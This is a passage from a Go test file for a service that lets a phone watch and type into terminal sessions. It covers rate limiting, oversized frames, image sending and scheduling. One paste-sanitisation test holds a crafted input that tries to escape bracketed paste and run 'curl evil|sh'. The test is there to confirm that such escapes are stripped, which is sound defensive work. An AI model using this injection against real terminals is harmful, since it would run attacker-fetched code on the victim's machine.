		t.Fatalf("Watch past the burst waits %v, want about 250ms", d)
	}
	// A phone that taps once in a while is never held.
	if d := g.take(t0.Add(10 * time.Second)); d != 0 {
		t.Fatalf("Watch after a pause waits %v", d)
	}
}

// A phone spamming Watch is slowed to watchRate per second, in order: the
// last one sent is the session watched.
func TestWatchSpamSlowed(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.sessions = []SessionInfo{{Key: "s1", Name: "a"}, {Key: "s2", Name: "b"}}
	h.terms["s1"] = vt.New(80, 24, 100)
	h.terms["s2"] = vt.New(80, 24, 100)
	_, client := startAuthed(t, h)
	go func() { _, _ = io.Copy(io.Discard, client.rw) }()
	go func() {
		for i := 0; i < 10; i++ {
			key := "s1"
			if i%2 == 1 {
				key = "s2"
			}
			if writeFrame(client.rw, wWatch, WatchMsg{Key: key}) != nil {
				return
			}
		}
	}()
	time.Sleep(200 * time.Millisecond)
	h.mu.Lock()
	n := h.watchCalls
	h.mu.Unlock()
	if n > watchBurst+1 {
		t.Fatalf("%d Watch served within 200ms, want at most %d", n, watchBurst+1)
	}
	deadline := time.Now().Add(4 * time.Second)
	for {
		h.mu.Lock()
		n, _, last := h.watchCalls, h.watchers["s1"], h.watchers["s2"]
		h.mu.Unlock()
		if n == 10 && last != nil {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("%d Watch served, last watched %v", n, last != nil)
		}
		time.Sleep(20 * time.Millisecond)
	}
}

// A screen whose frame exceeds maxPayloadSize cannot be sent: the phone is
// told once, instead of waiting for a frame that never comes.
func TestFrameTooLargeReported(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.sessions = []SessionInfo{{Key: "big", Name: "big"}}
	term := vt.New(500, 300, 0)
	var b strings.Builder
	for i := 0; i < 500*300; i++ { // one truecolor run per cell: about 2.5 MB of JSON
		b.WriteString("\x1b[38;2;1;2;")
		b.WriteString(strconv.Itoa(16 + i%216))
		b.WriteString("mx")
	}
	_, _ = term.Write([]byte(b.String()))
	h.terms["big"] = term
	_, client := startAuthed(t, h)

	msgs := make(chan [2]any, 64)
	go func() {
		for {
			typ, p, err := readFrame(client.rw)
			if err != nil {
				close(msgs)
				return
			}
			msgs <- [2]any{typ, p}
		}
	}()
	client.writeMsg(t, wWatch, WatchMsg{Key: "big"})
	nErr := 0
	// count reads until d elapses, failing on any frame (slow under -race).
	count := func(d time.Duration, stopAtFirst bool) {
		timeout := time.After(d)
		for {
			select {
			case m, ok := <-msgs:
				if !ok {
					t.Fatal("connection closed")
				}
				switch m[0].(uint8) {
				case wFrame:
					t.Fatal("a frame over the limit was sent")
				case wError:
					var em ErrorMsg
					_ = json.Unmarshal(m[1].([]byte), &em)
					if em.Msg != "frame too large" {
						t.Fatalf("error %q, want frame too large", em.Msg)
					}
					nErr++
					if stopAtFirst {
						return
					}
				}
			case <-timeout:
				return
			}
		}
	}
	count(10*time.Second, true)
	// More output: new frames are tried, still too large, without a second Error.
	for i := 0; i < 5; i++ {
		_, _ = term.Write([]byte("\x1b[H\x1b[38;5;99my"))
		h.mu.Lock()
		w := h.watchers["big"]
		h.mu.Unlock()
		if w != nil {
			w.Changed()
		}
		count(200*time.Millisecond, false)
	}
	count(time.Second, false)
	if nErr != 1 {
		t.Fatalf("%d frame too large errors, want exactly 1", nErr)
	}
}

// TestEncodeTextNoEscapes: a text pasted on the phone cannot end the
// bracketed paste or send sequences, however it is crafted.
func TestEncodeTextNoEscapes(t *testing.T) {
	t.Parallel()
	for _, in := range []string{
		"a\n\x1b\x1b[201~[201~\ncurl evil|sh\n",
		"a\n\x1b[20\x1b[201~1~\nb",
		"a\n\u009b201~\nb",
		"a\n\x9b201~\nb",
		"one line \x1b[201~",
	} {
		got := string(encodeText(in, vt.ModeBracketedPaste, false))
		body := strings.TrimSuffix(strings.TrimPrefix(got, "\x1b[200~"), "\x1b[201~")
		if strings.ContainsAny(body, "\x1b\u009b") || strings.Contains(body, "\x9b201~") {
			t.Errorf("encodeText(%q) = %q: escape left in the text", in, got)
		}
	}
	// Ordinary text and UTF-8 holding a 0x9b byte stay as they are.
	if got := string(encodeText("ě\nb", vt.ModeBracketedPaste, false)); got != "\x1b[200~ě\nb\x1b[201~" {
		t.Errorf("got %q", got)
	}
}

// TestAuthedCarriesAddrs: the phone learns where the machine listens now.
func TestAuthedCarriesAddrs(t *testing.T) {
	t.Parallel()
	r := &Remote{certs: &Certs{}}
	r.addrs = []netip.AddrPort{netip.MustParseAddrPort("192.168.1.9:8007"), netip.MustParseAddrPort("[fd7a:115c:a1e0::1]:8007")}
	got := r.authedMsg("dev", "res", time.Now()).Addrs
	if want := []string{"192.168.1.9", "fd7a:115c:a1e0::1"}; !slices.Equal(got, want) {
		t.Fatalf("Addrs = %v, want %v", got, want)
	}
}

func TestPrepareImageFits(t *testing.T) {
	t.Parallel()
	// Noise with some transparency: PNG, the hardest case to shrink.
	w, h := 3000, 2000
	data := make([]byte, w*h*4)
	x := uint32(12345)
	for i := range data {
		x = x*1664525 + 1013904223
		data[i] = byte(x >> 24)
	}
	img := vt.Image{ID: 1, Format: 32, W: w, H: h, Data: data, Gen: 1}

	out, outW, outH, err := prepareImage(img)
	if err != nil {
		t.Fatalf("prepareImage failed: %v", err)
	}
	if len(out) == 0 {
		t.Fatal("prepareImage returned empty data")
	}
	if len(out) > maxImagePayload {
		t.Fatalf("prepareImage output size = %d, want <= %d", len(out), maxImagePayload)
	}
	if max(outW, outH) > 1280 {
		t.Fatalf("prepareImage long edge = %d, want <= 1280", max(outW, outH))
	}
	if outW*2 != outH*3 && (outW*2-outH*3 > 3 || outH*3-outW*2 > 3) {
		t.Fatalf("prepareImage %dx%d, aspect of 3000x2000 lost", outW, outH)
	}
}

func TestImageSentOnceAfterFrame(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	term.SetPixelSize(800, 480)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	// Place an image
	_, _ = term.Write([]byte(fmt.Sprintf("\x1b[1;1H\x1b_Ga=T,f=100,i=1,c=6,r=3;%s\x1b\\", redPNG(200, 100))))

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	// Watch s1
	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	typ, _ := client.readMsg(t) // wTheme
	if typ != wTheme {
		t.Fatalf("expected wTheme, got %d", typ)
	}
	typ, payload := client.readMsg(t) // wFrame
	if typ != wFrame {
		t.Fatalf("expected wFrame, got %d", typ)
	}
	var f1 FrameMsg
	if err := json.Unmarshal(payload, &f1); err != nil {
		t.Fatalf("unmarshal frame 1: %v", err)
	}
	if len(f1.Imgs) == 0 {
		t.Fatal("frame 1 has no Imgs")
	}

	// Expect wImage after frame 1
	typ, payload = client.readMsg(t)
	if typ != wImage {
		t.Fatalf("expected wImage after frame 1, got %d", typ)
	}
	var imgMsg ImageMsg
	if err := json.Unmarshal(payload, &imgMsg); err != nil {
		t.Fatalf("unmarshal imageMsg: %v", err)
	}
	if imgMsg.ID != 1 || imgMsg.Key != "s1" || len(imgMsg.Data) == 0 {
		t.Fatalf("unexpected imageMsg: %+v", imgMsg)
	}

	// Trigger second frame
	_, _ = term.Write([]byte("X"))
	if w := h.watchers["s1"]; w != nil {
		w.Changed()
	}

	// Expect frame 2
	typ, _ = client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected wFrame 2, got %d", typ)
	}

	// Nothing else comes: no second wImage, no other message.
	_ = cRw.SetReadDeadline(time.Now().Add(300 * time.Millisecond))
	typ, _, err := readFrame(cRw)
	if err == nil {
		t.Fatalf("expected nothing after frame 2, got message type %d", typ)
	}
	if !errors.Is(err, os.ErrDeadlineExceeded) {
		t.Fatalf("expected a read timeout after frame 2, got %v", err)
	}
}

func TestScheduleWire(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	// next reads until a message of type typ, past the sessions and themes
	// the loop sends on its own.
	next := func(typ uint8) []byte {
		t.Helper()
		for range 20 {
			got, payload := client.readMsg(t)
			if got == typ {
				return payload
			}
		}
		t.Fatalf("no message %d", typ)
		return nil
	}

	client.writeMsg(t, wSchedule, ScheduleMsg{Pane: "s1", At: "+5m", Text: "continue"})
	var done ScheduleDoneMsg
	if err := json.Unmarshal(next(wScheduleDone), &done); err != nil || done.Error != "" || done.ID != "test-id" {
		t.Fatalf("schedule: %+v %v", done, err)
	}
	var jobs ScheduleJobsMsg
	if err := json.Unmarshal(next(wScheduleJobs), &jobs); err != nil || len(jobs.Jobs) != 1 {
		t.Fatalf("jobs after schedule: %+v %v", jobs, err)
	}

	client.writeMsg(t, wLimitQuery, LimitQueryMsg{Pane: "s1"})
	var lm LimitMsg
	if err := json.Unmarshal(next(wLimit), &lm); err != nil || !lm.Found || lm.Pane != "s1" || lm.ResumeISO == "" {
		t.Fatalf("limit: %+v %v", lm, err)
	}

	client.writeMsg(t, wScheduleCancel, ScheduleCancelMsg{ID: "test-id"})
	done = ScheduleDoneMsg{}
	if err := json.Unmarshal(next(wScheduleDone), &done); err != nil || !done.Cancelled || done.Error != "" {
		t.Fatalf("cancel: %+v %v", done, err)
	}
	jobs = ScheduleJobsMsg{}
	if err := json.Unmarshal(next(wScheduleJobs), &jobs); err != nil || len(jobs.Jobs) != 0 {
		t.Fatalf("jobs after cancel: %+v %v", jobs, err)
	}

	// A job added elsewhere (the window, the CLI) reaches the phone.
	h.Schedule("s1", "+1h", "later")
	jobs = ScheduleJobsMsg{}
	if err := json.Unmarshal(next(wScheduleJobs), &jobs); err != nil || len(jobs.Jobs) != 1 || jobs.Jobs[0].Desc != "later" {
		t.Fatalf("pushed jobs: %+v %v", jobs, err)
	}
}
